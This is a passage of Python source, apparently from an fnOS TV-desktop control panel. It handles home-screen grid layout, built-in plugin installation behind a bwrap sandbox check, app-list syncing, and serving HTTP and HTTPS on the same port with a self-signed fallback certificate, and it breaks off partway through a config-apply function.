PLUGIN_CLI = "/usr/local/bin/fnos-tv-plugin"
PLUGIN_UPLOAD_MAX = 16 * 1024 * 1024


# ---- 首页 5×4 网格（拖动摆放，不许重叠）
def _tv_conf_load():
    """读 tv_apps.json（坏文件当空表，绝不让面板 500）。"""
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return {"home": [], "apps": []}
    if not isinstance(data, dict):
        return {"home": [], "apps": []}
    apps = [a for a in (data.get("apps") or []) if isinstance(a, dict)]
    home = [n for n in (data.get("home") or []) if isinstance(n, str)]
    return {"home": home, "apps": apps}


def _layout_key(app):
    """一条记录在网格里的唯一键：插件用 id，普通应用用名字。"""
    if str((app or {}).get("type")) == "plugin":
        return "p:" + str((app or {}).get("plugin") or (app or {}).get("name") or "")
    return "n:" + str((app or {}).get("name") or "")


def _layout_catalog(conf):
    """面板网格要画的清单 = tv_apps.json 的 apps + 已启用插件（与桌面一致）。"""
    catalog = [dict(a) for a in (conf.get("apps") or []) if isinstance(a, dict)]
    have = {_layout_key(a) for a in catalog}
    if tv_plugin is not None:
        try:
            for rec in tv_plugin.app_records():
                if _layout_key(rec) not in have:
                    catalog.append(rec)
                    have.add(_layout_key(rec))
        except Exception as exc:                        # noqa: BLE001
            log("网格读插件失败：%r" % (exc,))
    return catalog


def _layout_home(conf, catalog):
    home = [n for n in (conf.get("home") or []) if isinstance(n, str)]
    # 插件装上就该在首页（启动器就是这么补的），网格里也照着画，否则用户在
    # 面板里看不到它、也就没法拖。
    names = {a.get("name") for a in catalog}
    for a in catalog:
        if str(a.get("type")) == "plugin" and a.get("name") in names:
            if a.get("name") not in home:
                home.append(a.get("name"))
    return home


def _layout_state():
    if home_grid is None:
        return {"ok": False, "error": "网格模块未加载：%s"
                % (HOME_GRID_IMPORT_ERROR or "未知"), "items": []}
    conf = _tv_conf_load()
    if not conf.get("apps"):
        # 清单还没生成就读：面板一打开就拿到空表，网格画成 20 个空格子，
        # 用户以为「首页布局卡住了」（真机反馈过）。安装步骤要到第 16 步才
        # 写清单，而这之前面板早就被动过了。这里按需补一次默认清单。
        try:
            ensure_tv_apps_conf()
        except Exception as exc:                     # noqa: BLE001
            log("面板补默认应用清单失败：%r" % (exc,))
        conf = _tv_conf_load()
    catalog = _layout_catalog(conf)
    home = _layout_home(conf, catalog)
    placed, holes = home_grid.plan_home_grid(home, catalog)
    items = []
    for p in placed:
        app = p["app"]
        items.append({"key": _layout_key(app),
                      "name": app.get("name") or "",
                      "type": str(app.get("type") or "url"),
                      "plugin": app.get("plugin") or "",
                      "icon": app.get("icon") or "",
                      "size": [p["w"], p["h"]],
                      "pos": [p["x"], p["y"]],
                      "pinned": bool(p.get("pinned"))})
    return {"ok": True, "cols": home_grid.HOME_COLS, "rows": home_grid.HOME_ROWS,
            "cells": home_grid.HOME_COLS * home_grid.HOME_ROWS,
            "items": items, "holes": holes}


def _layout_auto_pos(key):
    """这一条在「一条钉位都没有」时会自动落在哪。

    用来识别「多余的钉子」：某次保存把当时那个自动位置写成了 pos，之后哪怕
    插件卸了、应用多了，它也就永远钉在那儿了——真机上「相册常年待在第 3 行」
    就是这么来的（当时前两行被天气/仪表盘占着）。拖回原位时顺手把 pos 摘掉，
    免得一个临时位置变成永久设置。
    """
    if home_grid is None:
        return None
    conf = _tv_conf_load()
    catalog = [{k: v for k, v in a.items() if k != "pos"}
               for a in _layout_catalog(conf)]
    home = _layout_home(conf, catalog)
    placed, _holes = home_grid.plan_home_grid(home, catalog)
    for p in placed:
        if _layout_key(p["app"]) == key:
            return p["x"], p["y"]
    return None


def _layout_reset():
    """清掉所有钉位：首页回到默认排法（行优先、应用在前、插件往后）。

    返回 (ok, error, cleared)。插件与普通应用的位置各存一处，都要清。
    """
    if home_grid is None:
        return False, "网格模块未加载", 0
    cleared = 0
    with _TV_APPS_LOCK:
        fresh = _tv_conf_load()
        for a in fresh.get("apps") or []:
            if isinstance(a, dict) and a.pop("pos", None) is not None:
                cleared += 1
        if not _tv_apps_write(fresh.get("home") or [], fresh.get("apps") or []):
            return False, "写清单失败", cleared
    if tv_plugin is not None:
        try:
            for ent in tv_plugin.enabled_plugins():
                pid = str(ent.get("id") or "")
                if not pid:
                    continue
                had = ent.get("pos") is not None
                if tv_plugin.set_pos(pid, None) is None:
                    return False, "插件位置写回失败：%s" % pid, cleared
                if had:
                    cleared += 1
        except Exception as exc:                     # noqa: BLE001
            return False, "读插件注册表失败：%r" % (exc,), cleared
    return True, "", cleared


def _layout_move(key, pos):
    """把某一条挪到 pos；不合法（出界/撞人）就不动，返回 (ok, error)。"""
    if home_grid is None:
        return False, "网格模块未加载"
    conf = _tv_conf_load()
    catalog = _layout_catalog(conf)
    home = _layout_home(conf, catalog)
    placed, _holes = home_grid.plan_home_grid(home, catalog)
    if not isinstance(key, str) or not key:
        return False, "缺少 key"
    target = next((p for p in placed if _layout_key(p["app"]) == key), None)
    if target is None:
        return False, "网格里没有这一条（可能已经不在首页）"
    app = target["app"]
    if pos is None:
        new_pos = None
    else:
        if not (isinstance(pos, (list, tuple)) and len(pos) == 2):
            return False, "pos 必须是 [列, 行]"
        try:
            x, y = int(pos[0]), int(pos[1])
        except (TypeError, ValueError):
            return False, "pos 必须是整数格子"
        ok, why = home_grid.can_place(placed, lambda p: _layout_key(p["app"]),
                                      key, target["w"], target["h"], x, y)
        if not ok:
            return False, why
        new_pos = [x, y]
    # 拖回「本来就会自动落在」的位置，就不写 pos：否则一次拖动就把当时的
    # 自动位置固化成永久钉子（真机上相册卡在第 3 行就是这么留下的）。
    if new_pos is not None:
        auto = _layout_auto_pos(key)
        if auto is not None and (int(new_pos[0]), int(new_pos[1])) == auto:
            new_pos = None
    if str(app.get("type")) == "plugin":
        if tv_plugin is None:
            return False, "插件模块未加载"
        pid = str(app.get("plugin") or "")
        if tv_plugin.set_pos(pid, new_pos) is None:
            return False, "注册表里没有这个插件"
        return True, ""
    # 普通应用：位置写在 tv_apps.json 的条目里（面板整份清单的保存会顺手带走）
    with _TV_APPS_LOCK:
        fresh = _tv_conf_load()
        hit = None
        for a in fresh.get("apps") or []:
            if isinstance(a, dict) and _layout_key(a) == key:
                hit = a
                break
        if hit is None:
            return False, "清单里没有这一条"
        if new_pos is None:
            hit.pop("pos", None)
        else:
            hit["pos"] = [int(new_pos[0]), int(new_pos[1])]
        if not _tv_apps_write(fresh.get("home") or [], fresh.get("apps") or []):
            return False, "写清单失败"
    return True, ""


# 随包自带的内置插件：源码在 app/server/builtin-plugins/（打包时从
# plugins/examples/ 拷进来），安装时扫一遍、缺哪个补哪个，装进注册表但
# enabled=False——桌面默认不显示，用户在面板「插件」页点「启用」才上桌面。
BUILTIN_PLUGIN_IDS = ("weather", "sysmon", "pet_douya")


def builtin_plugins_dir():
    return os.path.join(APPDEST, "server", "builtin-plugins")


def ensure_builtin_plugins():
    """把随包内置插件补进注册表（幂等，默认不启用）。

    只补注册表里没有的 id：用户已经启用的保持启用，用户改过的版本也不覆盖，
    否则每次升级都会把用户的选择抹回「关闭」。
    """
    if tv_plugin is None:
        return 0
    root = builtin_plugins_dir()
    if not os.path.isdir(root):
        log("内置插件目录不存在，跳过：%s" % root)
        return 0
    try:
        reg = tv_plugin.load_registry()
    except Exception as exc:                        # noqa: BLE001
        log("内置插件读注册表失败：%r" % (exc,))
        return 0
    have = set((reg.get("plugins") or {}).keys())
    added = 0
    for pid in BUILTIN_PLUGIN_IDS:
        src = os.path.join(root, pid + ".py")
        if not os.path.isfile(src):
            log("内置插件源码缺失：%s" % src)
            continue
        try:
            with open(src, "r", encoding="utf-8") as fh:
                text = fh.read()
        except OSError as exc:                      # noqa: BLE001
            log("内置插件源码读不出来 %s：%r" % (pid, exc))
            continue
        if pid in have:
            # 已登记过：包里这版更新就换上，开关和位置都跟着用户走。
            # 以前这里直接跳过，于是包里改的默认参数（豆芽 360→720 之类）
            # 升级完一点没变，看着像"新版本根本没改"。
            try:
                got = tv_plugin.refresh_builtin(text)
            except Exception as exc:                # noqa: BLE001
                log("内置插件刷新失败 %s：%r" % (pid, exc))
                continue
            if got:
                added += 1
                log("内置插件已更新到包内版本：%s %s（启用状态保持 %s）"
                    % (got["manifest"].get("name") or pid,
                       got["manifest"].get("version") or "",
                       "开" if got["entry"].get("enabled") else "关"))
            continue
        try:
            got, _dir = tv_plugin.install_source(text, enabled=False)
            if got:
                added += 1
                log("内置插件已装（默认关闭）：%s %s"
                    % (got["manifest"].get("name") or pid,
                       got["manifest"].get("version") or ""))
        except Exception as exc:                    # noqa: BLE001
            log("内置插件安装失败 %s：%r" % (pid, exc))
    return added


_PLUGIN_SANDBOX_CACHE = {"at": 0.0, "ok": None, "reason": ""}


def plugin_sandbox_status(max_age=300):
    """插件隔离能力：这台机器能不能真的起 bwrap。

    2.7.83 起没有沙箱就不允许启用/安装插件（fail-closed）。启动器那边的
    宿主进程会再探一次并拒绝直跑，这里的结果决定面板是否放行、以及插件页
    上显示什么原因。探测带缓存，避免每次刷新页面都跑一次子进程。
    """
    now = time.time()
    cache = _PLUGIN_SANDBOX_CACHE
    if cache["ok"] is not None and now - float(cache["at"] or 0) < max_age:
        return {"ok": bool(cache["ok"]), "reason": cache["reason"]}
    bin_path = "/usr/bin/bwrap"
    ok = False
    reason = ""
    if not (os.path.isfile(bin_path) and os.access(bin_path, os.X_OK)):
        reason = "没有找到 bwrap（%s）" % bin_path
    else:
        true_bin = "/usr/bin/true" if os.path.isfile("/usr/bin/true") else "/bin/true"
        rc, out = run([bin_path, "--ro-bind", "/usr", "/usr",
                       "--ro-bind-try", "/lib", "/lib",
                       "--ro-bind-try", "/lib64", "/lib64",
                       "--ro-bind-try", "/bin", "/bin",
                       true_bin], timeout=5)
        ok = rc == 0
        if not ok:
            reason = "bwrap 起不来：%s" % (out or "").strip()[:160]
    cache.update({"at": now, "ok": ok, "reason": reason})
    if not ok:
        log("插件隔离不可用：%s" % reason)
    return {"ok": ok, "reason": reason}


def _plugins_state():
    """插件列表。只用注册表里已有的信息，不启动任何插件进程。"""
    if tv_plugin is None:
        return {"ok": False, "available": False,
                "error": "插件模块未加载：%s" % (PLUGIN_IMPORT_ERROR or "未知"),
                "plugins": []}
    try:
        ents = tv_plugin.enabled_plugins()
        reg = tv_plugin.load_registry()
    except Exception as exc:                        # noqa: BLE001
        return {"ok": False, "available": False,
                "error": "读注册表失败：%r" % (exc,), "plugins": []}
    out = []
    for pid, ent in (reg.get("plugins") or {}).items():
        man = ent.get("manifest") or {}
        tile = man.get("tile") or {}
        out.append({
            "id": pid,
            "name": man.get("name") or pid,
            "version": man.get("version") or "",
            "author": man.get("author") or "",
            "desc": man.get("desc") or man.get("description") or "",
            "enabled": bool(ent.get("enabled")),
            "span": tile.get("span") or 1,
            "size": tile.get("size") or [min(2, tile.get("span") or 1), 1],
            "layout": tile.get("layout") or "hero",
            "refresh": tile.get("refresh") or 600,
            "permissions": man.get("permissions") or [],
            "dir": ent.get("dir") or "",
            "kind": tv_plugin.manifest_kind(man),
            "pet": man.get("pet") or None,
            "builtin": pid in BUILTIN_PLUGIN_IDS,
            "has_tile": bool(man.get("tile")) and tv_plugin.manifest_kind(man) == "tile",
            "has_pages": bool(man.get("pages")),
            "installed_at": ent.get("installed_at") or "",
        })
    out.sort(key=lambda x: (not x["enabled"], x["name"]))
    return {"ok": True, "available": True, "plugins": out,
            "enabled_count": len(ents), "max_span": tv_plugin.MAX_SPAN,
            "sandbox": plugin_sandbox_status(),
            "root": tv_plugin.PLUGINS_ROOT}


def _drop_plugin_from_conf(pid):
    """插件被停用/卸载后，把它从 tv_apps.json 的 apps/home 里摘掉。

    启动器本身会按注册表过滤（enabled_plugins），这里再摘一次是为了让面板
    自己的「应用」页也不留一条点不开的幽灵条目。
    """
    if not pid:
        return
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            conf = json.load(fh)
    except (OSError, ValueError):
        return
    apps = conf.get("apps") or []
    keep = [a for a in apps
            if not (isinstance(a, dict) and a.get("type") == "plugin"
                    and str(a.get("plugin") or "") == pid)]
    if len(keep) == len(apps):
        return
    names = {a.get("name") for a in apps if a not in keep}
    home = [n for n in (conf.get("home") or []) if n not in names]
    _tv_apps_write(home, keep)


def app_start_pkg(pkg):
    """让应用中心启动一个已安装的包（面板非 root 时经 helper）。"""
    if not am_root():
        if not spool_write("app.pkg", pkg):
            return {"ok": False, "rc": 1, "state": "",
                    "error": "投递文件不可用（/run/fntv）"}
        got = helper_json("app-start", "saved", timeout=200, default=None)
        if not isinstance(got, dict):
            return {"ok": False, "rc": 1, "state": "",
                    "error": "特权 helper 未返回结果"}
        if not got.get("ok"):
            got["error"] = (got.get("out") or "")[-200:] or "启动失败"
        return got
    rc, out = run(["appcenter-cli", "start", pkg], timeout=180)
    src, _ = run(["appcenter-cli", "status", pkg], timeout=30)
    state = (src or "").strip().splitlines()[-1:] or [""]
    return {"ok": rc == 0, "rc": rc, "state": state[0],
            "error": "" if rc == 0 else (out or "")[-200:]}


def _plugin_cli(*args, timeout=120):
    """调安装 CLI。CLI 是唯一动插件目录的地方（面板不自己解包）。"""
    cmd = [PLUGIN_CLI] + [str(a) for a in args]
    if not os.path.exists(PLUGIN_CLI):
        cmd = [sys.executable, os.path.join(os.path.dirname(__file__),
                                            "tv_plugin_register.py")] + \
              [str(a) for a in args]
    rc, out = run(cmd, timeout=timeout)
    return rc, (out or "").strip()


def _report_dead_entries(names):
    """清单里暂时用不了的条目只记一次日志（sync 每 60 秒跑一轮，别刷屏）。"""
    key = tuple(sorted(names))
    if key in _DEAD_ENTRIES_REPORTED:
        return
    _DEAD_ENTRIES_REPORTED.add(key)
    log("电视清单里 %d 条暂时用不了（记录保留，桌面端暂不显示）：%s"
        % (len(names), "、".join(names[:8])))


def sync_new_apps_into_conf():
    """把「新装、还没进过电视桌面」的应用补进 apps（只进第二页，不动首页）。

    用户规格：新安装的应用默认出现在「全部应用」，要上首页由用户在面板里选。
    整个读-改-写持 _TV_APPS_LOCK（BUG-3），避免覆盖并发的 POST 保存。
    """
    with _TV_APPS_LOCK:
        return _sync_new_apps_into_conf_unlocked()


def _sync_new_apps_into_conf_unlocked():
    # 先做一次清单收敛（幂等），再读盘：老清单没收敛时，任何一次写盘都会把
    # 三十多条老条目原样钉住，之后就再也没机会收了（真机 2.3.0 踩过：
    # 装完 schema 已经是 2，条目还是 38 条）。
    try:
        migrate_tv_apps_schema()
    except Exception as exc:                        # noqa: BLE001
        log("清单收敛异常：%r" % (exc,))
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return False
    if not isinstance(data, dict):
        return False
    apps = data.get("apps")
    home = data.get("home")
    if not isinstance(apps, list):
        apps = []
    if not isinstance(home, list):
        home = []
    # 先剔除指向「没装的应用」的旧条目（老版本的写死清单会留下这种死项）。
    # 注意：home 是用户在面板里手动选的首页偏好，可用性判断只用于桌面端
    # 展示过滤，**不能**在这里把用户选中的应用一并踢出首页。旧版这么做过：
    # 旧形态入口判死被剔除后，discover 随后以新形态把应用扫回「全部应用」，
    # 首页槽位却被空出并由排在前面的应用补齐，应用再也回不到首页
    # （真机 1.10.4 升级后：直播、夸克网盘被挤出首页，仍留在全部应用）。
    # 第 9 项：扫描只刷新、不删记录。老版本在这里把「指向未安装应用」的条目
    # 直接剔掉，于是应用一停/一升级没起来，用户在面板里加的记录就没了，装回
    # 来也不会自己回来。现在条目一律保留，可用性由桌面端渲染时判断
    # （launcher 的 filter_available），不可用的记录只记一条日志。
    apps = [a for a in apps if isinstance(a, dict)]
    dead = [str(a.get("name") or "?") for a in apps
            if not tv_entry_available(a)]
    if dead:
        _report_dead_entries(dead)
    # 应用改过名的旧条目就地更新，并把同 URL 的重复项合并掉
    try:
        renamed, deduped = migrate_tv_apps(apps)
    except Exception:
        renamed, deduped = 0, 0
    if renamed or deduped:
        data["apps"] = apps
        # 首页里的旧名同步改成新名（不能直接丢掉），保序去重留给下面统一清洗
        home = [TV_APP_RENAMES.get(n, n) if isinstance(n, str) else n
                for n in home]
        data["home"] = home
        try:
            atomic_write(TV_APPS_CONF, json.dumps(data, ensure_ascii=False,
                                                  indent=2), mode=0o644)
            sync_tv_conf_mirror()
            log("电视清单更新：改名 %d 条、合并重复 %d 条" % (renamed, deduped))
        except OSError:
            pass
    # 内置/自建条目定义对齐：实现形态从网页站切到本地后端时（如文件管理
    # {nas}/ → 127.0.0.1:8768），刷新老清单留存的旧 URL/type/cmd；home 不动。
    try:
        refreshed = refresh_builtin_entries(apps)
    except Exception:
        refreshed = 0
    if refreshed:
        data["apps"] = apps
        try:
            atomic_write(TV_APPS_CONF, json.dumps(data, ensure_ascii=False,
                                                  indent=2), mode=0o644)
            sync_tv_conf_mirror()
            log("内置入口定义对齐 %d 条" % refreshed)
        except OSError:
            pass
    # 网页版「影视」退役（1.11.31）：老清单里删条目，首页格位换成影视TV。
    try:
        apps, home, retired = retire_legacy_media_entry(apps, home)
    except Exception:
        retired = 0
    if retired:
        data["apps"] = apps
        data["home"] = home
        try:
            atomic_write(TV_APPS_CONF, json.dumps(data, ensure_ascii=False,
                                                  indent=2), mode=0o644)
            sync_tv_conf_mirror()
            log("电视清单：网页版「影视」已退役 %d 条，由影视TV接管" % retired)
        except OSError:
            pass
    # 首页只清洗空名/重复项，不按 apps 现状补齐：精简版首页固定 5 格，
    # 没填满就由桌面端画「未添加」占位（点它提示去面板添加）。以前这里会
    # 按清单顺序把空格填满，用户排好的位置天天被自动改。
    home_clean, seen = [], set()
    for n in home:
        if not isinstance(n, str):
            continue
        n = n.strip()
        if not n or n in seen:
            continue
        seen.add(n)
        home_clean.append(n)
    home_clean = home_clean[:MAX_HOME_SLOTS]
    home_changed = home_clean != home
    home = home_clean
    data["home"] = home
    # 这里刻意**不做**自动新增：清单只装用户在面板里手动添加的应用。
    # 老版本这套逻辑把 /var/apps 里所有能打开的应用都塞进「全部应用」，
    # 用户装个东西电视上就多一块磁贴、卸载又少一块，改个名还会重复；
    # discover_installed_apps() 现在只服务面板的「可选应用」下拉框。
    # BUG-3 修复：补图标的持久化从 GET 挪到这里（GET 必须只读）。
    try:
        fixed_icons = backfill_app_icons(apps)
    except Exception:
        fixed_icons = 0
    try:
        webconfig_fixed = fix_webconfig_tiles(apps)
    except Exception:
        webconfig_fixed = 0
    try:
        origin_fixed = ensure_entry_origins(apps)
    except Exception:
        origin_fixed = 0
    # 这里刻意**不补**默认项：补只在安装/升级入口（ensure_tv_apps_conf）做一次。
    # 每分钟的 sync 也补的话，用户在面板里删掉的应用下一分钟就自己回来了。
    if home_changed or fixed_icons or origin_fixed or webconfig_fixed:
        _tv_apps_write(home, apps)
        if fixed_icons:
            log("已为 %d 个应用补上应用中心图标" % fixed_icons)
        if origin_fixed:
            log("已为 %d 条老记录补上来源标记（默认 %d 条 / 手动 %d 条）" % (
                origin_fixed,
                sum(1 for a in apps if a.get("added_by") == TV_ENTRY_DEFAULT),
                sum(1 for a in apps if a.get("added_by") == TV_ENTRY_USER)))
    return False


def _self_signed_cert():
    """飞牛自己那张证书拿不到时，签一张兜底用（只在本机生成一次，长期复用）。"""
    d = os.path.join(PKGETC, "panel-tls")
    crt = os.path.join(d, "panel.crt")
    key = os.path.join(d, "panel.key")
    if os.path.exists(crt) and os.path.exists(key):
        return crt, key
    try:
        os.makedirs(d, mode=0o700, exist_ok=True)
        subprocess.run(
            ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
             "-keyout", key, "-out", crt, "-days", "3650",
             "-subj", "/O=fnOS/CN=fnOS"],
            check=True, timeout=30,
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        os.chmod(key, 0o600)
        log("面板 TLS：已生成自签证书 %s" % crt)
        return crt, key
    except Exception as exc:                      # noqa: BLE001
        log("面板 TLS：自签证书生成失败（%r），只接受 http" % (exc,))
        return None, None


def _panel_tls_context():
    """面板端口上的 TLS 上下文。

    真机 2026-12-12：别人首次装完，从飞牛 App 里点「飞牛TV桌面」只有一屏
    「192.168.1.22 拒绝连接」。服务本身是好的——同一时刻 curl 18620 回 200，
    5666/5667 的网关入口也回 200。坏在 scheme：App 从 https 的主界面点进来
    会照着套 https，于是去连 https://<nas>:18620，而我们只讲明文 HTTP，
    TLS 握手直接被 RST，浏览器就报「拒绝连接」。同一个地址 http 打开是好的。

    所以在同一个端口上认首字节：0x16 是 TLS ClientHello，就地拿证书握手；
    其余仍按 HTTP 走。证书优先用飞牛自己的那张（cn=fnOS；App 访问 5667 用的
    就是它，说明它不校验主机名），拿不到再自签一张。
    """
    crt, key = "/usr/trim/nginx/conf/server.crt", "/usr/trim/nginx/conf/server.key"
    if not (os.path.exists(crt) and os.path.exists(key)):
        crt, key = _self_signed_cert()
    if not (crt and key):
        return None
    try:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(crt, key)
        log("面板 TLS：已用 %s（同一端口同时接受 http / https）" % crt)
        return ctx
    except Exception as exc:                      # noqa: BLE001
        log("面板 TLS：证书加载失败（%r），只接受 http" % (exc,))
        return None


class _PanelHTTPServer(ThreadingHTTPServer):
    """面板的 TCP 端口：http / https 同端口，外加一个够大的 accept 队列。

    backlog：Linux 默认 5 太窄了。App 打开面板是一口气十几条请求（HTML +
    静态资源 + 那几个轮询接口），服务端稍慢一点，新连接就被内核丢掉，
    客户端看到的是 ERR_CONNECTION_REFUSED——和「面板没起来」一模一样。
    """

    daemon_threads = True
    request_queue_size = 128
    tls_context = None

    def get_request(self):
        sock, addr = super().get_request()
        ctx = self.tls_context
        if ctx is None:
            return sock, addr
        head = b""
        try:
            sock.settimeout(10)
            head = sock.recv(1, socket.MSG_PEEK)
        except OSError:
            head = b""
        if head == b"\x16":                       # TLS ClientHello
            try:
                sock.settimeout(None)
                sock = ctx.wrap_socket(sock, server_side=True)
            except (ssl.SSLError, OSError):
                try:
                    sock.close()
                except OSError:
                    pass
                raise OSError("TLS 握手失败")
        else:
            try:
                sock.settimeout(None)
            except OSError:
                pass
        return sock, addr


class _UnixHTTPServer(ThreadingMixIn, UnixStreamServer):
    """
    unix socket 上的 HTTP 服务。

    BaseHTTPRequestHandler 默认按 TCP 处理，client_address 是空字符串时
    address_string() 会索引失败；这里补一个地址字符串，日志照常可打。

    审计 v2 F-19A：原来所有 unix 连接都返回同一个键 ("unix", 0)，
    限速器把它当成「同一个来源」——任何本机进程连续错 5 次密码，
    **别人的**正确登录也会被一起锁掉（本机 DoS，而且日志里分不清是谁）。
    现在用 SO_PEERCRED 拿对端 uid/pid 当键，每个进程独立计数。
    """

    daemon_threads = True
    allow_reuse_address = True

    # Linux: SO_PEERCRED = 17，struct ucred {pid, uid, gid}
    _SO_PEERCRED = 17

    def get_request(self):
        sock, _ = super().get_request()
        peer = "unix"
        try:
            import struct
            raw = sock.getsockopt(socket.SOL_SOCKET, self._SO_PEERCRED,
                                  struct.calcsize("3i"))
            pid, uid, gid = struct.unpack("3i", raw)
            peer = "unix:%d:%d" % (uid, pid)
        except (OSError, ValueError, ImportError):
            pass
        return sock, (peer, 0)


def cmd_serve(args):
    # 面板绝不能以 root 常驻：降权后所有特权动作都走 helper。
    # 这条闸也是「以后有人手工改回去」的兜底——unit 里本来就已经是 User=fnos-desktop。
    if am_root():
        msg = ("面板拒绝以 root 运行：请用 fnos-desktop-panel.service"
               "（User=fnos-desktop）启动，特权动作走 /usr/lib/fntv/privileged/fntv。")
        try:
            log(msg)
        except Exception:                          # noqa: BLE001
            pass
        print(msg, file=sys.stderr)
        return 2
    os.makedirs(PKGVAR, exist_ok=True)
    # 默认凭据先落盘：面板的「默认开启密码」不是靠代码兜底，而是配置里真有
    # 这个值——否则 /api/config 显示不出状态，用户也不知道该拿什么登录。
    ensure_default_panel_cred()

    def _sync_loop():
        while True:
            try:
                sync_new_apps_into_conf()
            except Exception:
                pass
            try:
                boost_mic_capture_gain()
            except Exception:
                pass
            time.sleep(60)

    threading.Thread(target=_sync_loop, name="tv-apps-sync", daemon=True).start()
    # 启动时先同步一次：GET /api/tv-apps 已经改成只读（见该分支注释），
    # 不先在启服务前补一次的话，面板刚起来那 60 秒内看不到新装的应用。
    try:
        sync_new_apps_into_conf()
    except Exception:
        pass
    try:
        sync_live_source_mirror()
    except Exception:
        pass
    try:
        boost_mic_capture_gain(force=True)
    except Exception:
        pass

    # 本机口令的桌面侧镜像写在桌面用户家目录（面板用户无写权限），
    # 交给 helper 同步一次；失败不影响端口服务。
    def _token_sync():
        try:
            helper("local-token", timeout=30)
        except Exception:                          # noqa: BLE001
            pass

    threading.Thread(target=_token_sync, name="local-token", daemon=True).start()

    # 没有 local_auth 就没有本机口令这道闸：宁可起不来，也不裸奔。
    if local_auth is None:
        raise SystemExit("local_auth 模块缺失：安装不完整，面板拒绝启动")
    _tok, _created = local_auth.ensure()
    if not _tok:
        raise SystemExit("本机口令写不进去（%s）：面板拒绝启动" % local_auth.AUTH_PATH)
    log("本机口令就绪：%s（%s）" % (local_auth.AUTH_PATH,
                                  "新建" if _created else "已有"))

    server = _PanelHTTPServer(("0.0.0.0", args.port), Handler)
    server.daemon_threads = True
    server.tls_context = _panel_tls_context()
    log("面板服务已启动，端口 %s（tls=%s）"
        % (args.port, "on" if server.tls_context else "off"))
    server.serve_forever()


def cmd_desktop_apply(_args):
    conf = read_conf()
    ok = _ensure_lightdm_root(conf.get("root_login", "0"), conf.get("de", "tv"))
    print(json.dumps({"ok": bool(ok)}, ensure_ascii=False))
    return 0 if ok else 1


def cmd_display_state(_args):
    print(json.dumps(display_state(), ensure_ascii=False))
    return 0


def cmd_display_apply(args):
    state = display_apply(args.mode)
    print(json.dumps(state, ensure_ascii=False))
    return 0


def cmd_user_files(_args):
    conf = read_conf()
    user = conf.get("user") or detect_user()
    ok = ensure_user_files(user)
    cred_ok = _apply_album_creds_root(conf) if conf.get("nas_user") else True
    print(json.dumps({"ok": bool(ok and cred_ok), "user": user,
                      "creds": bool(cred_ok)}, ensure_ascii=False))
    return 0 if (ok and cred_ok) else 1


def _read_spool_json(path):
    try:
        with open(path, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return None
    return data if isinstance(data, dict) else None


def cmd_mediatv_apply(_args):
    patch = _read_spool_json(MEDIATV_SPOOL) or {}
    try:
        write_media_tv_config(patch)
    except Exception as exc:                       # noqa: BLE001
        print(json.dumps({"ok": False, "error": str(exc)}, ensure_ascii=False))
        return 1
    print(json.dumps(dict(media_tv_public(), ok=True), ensure_ascii=False))
    return 0


def cmd_mediatv_state(_args):
    print(json.dumps(media_tv_public(), ensure_ascii=False))
    return 0


def cmd_mediatv_login(_args):
    req = _read_spool_json(os.path.join(SPOOL_DIR, "mediatv.login")) or {}
    server = str(req.get("server") or "").strip()
    username = str(req.get("username") or "").strip()
    password = str(req.get("password") or "")
    try:
        cur, _user, _path = read_media_tv_config()
        server = server or (cur.get("server") or "")
        username = username or (cur.get("username") or "")
        password = password or (cur.get("password") or "")
        if not username or not password:
            raise RuntimeError("要填账号和密码（密码留空只能用已保存的那份）")
        token, base = media_tv_login(server, username, password)
        write_media_tv_config({"server": base, "username": username,
                               "password": password, "token": token})
    except Exception as exc:                       # noqa: BLE001
        print(json.dumps({"ok": False, "error": str(exc)}, ensure_ascii=False))
        return 1
    print(json.dumps(dict(media_tv_public(), ok=True, logged_in=True),
                     ensure_ascii=False))
    return 0


def cmd_local_token_sync(_args):
    """装/升级时生成唯一那份口令，并清掉旧副本（root 动作）。

    以前这里做的是「面板写权威副本 + 再往桌面用户家目录抄一份」，两份任一
    次写失败就静默分叉（面板认、桌面读不到 → 语音/AI 一律 401）。现在只有
    一份，抄写这件事不存在了，旧副本顺手删掉。
    """
    if local_auth is None:
        print(json.dumps({"ok": False, "error": "local_auth 模块缺失"},
                         ensure_ascii=False))
        return 1
    tok, created = local_auth.ensure()
    removed = local_auth.cleanup_legacy()
    ok = bool(tok)
    # 以 root 身份把属组/权限再钉一次：面板进程自己（非 root）chgrp 到桌面
    # 用户主组会 EPERM，只能靠目录继承；而安装早期目录属组还是 AppUsers，
    # 结果就是 fnos-desktop:AppUsers 0640 —— 桌面用户不在这个组，本机调用全 401。
    repaired = False
    if ok:
        try:
            os.chown(local_auth.AUTH_PATH, -1, local_auth._shared_gid())
            os.chmod(local_auth.AUTH_PATH, 0o640)
            repaired = True
        except OSError:
            pass
    print(json.dumps({"ok": ok, "created": created, "path": local_auth.AUTH_PATH,
                      "removed": removed, "repaired": repaired},
                     ensure_ascii=False))
    return 0 if ok else 1


def cmd_status_root(_args):
    print(json.dumps(_root_status_impl(), ensure_ascii=False))
    return 0


def cmd_mic_boost(_args):
    wrote = _mic_boost_impl(force=True)
    print(json.dumps({"ok": True, "wrote": int(wrote or 0)}, ensure_ascii=False))
    return 0


def cmd_apply(args):
    # apply 只改「显式传入」的字段，其余一律沿用磁盘上现有的值。
    #
    # 踩过的坑（1.9.66 -> 真机升级实测）：这里原来直接从命令行参数拼 values，
    # 而 validate() 内部又是 dict(DEFAULTS) 起步，于是没传的字段全部回落成
    # 默认空值，write_conf() 再把整份配置写回 —— 升级时 install_callback 不传
    # nas_user/nas_pass，面板里存好的 NAS 账号密码就被清空了。电视桌面所有
    # 应用（光鸭云盘 / 相册 / 影视）都靠它登录，清掉之后全部变成未登录。
    # 现在以 current 为基底，语义变成「打补丁」而不是「整份覆盖」。
    current = read_conf()
    values = dict(current)
    for k, v in vars(args).items():
        if k in DEFAULTS and v is not None:
            values[k] = v
    if getattr(args, "panel_pwd_stdin", False):
        # stdin 优先：调用方（安装/设置回调）用它替代 --panel-pwd
        try:
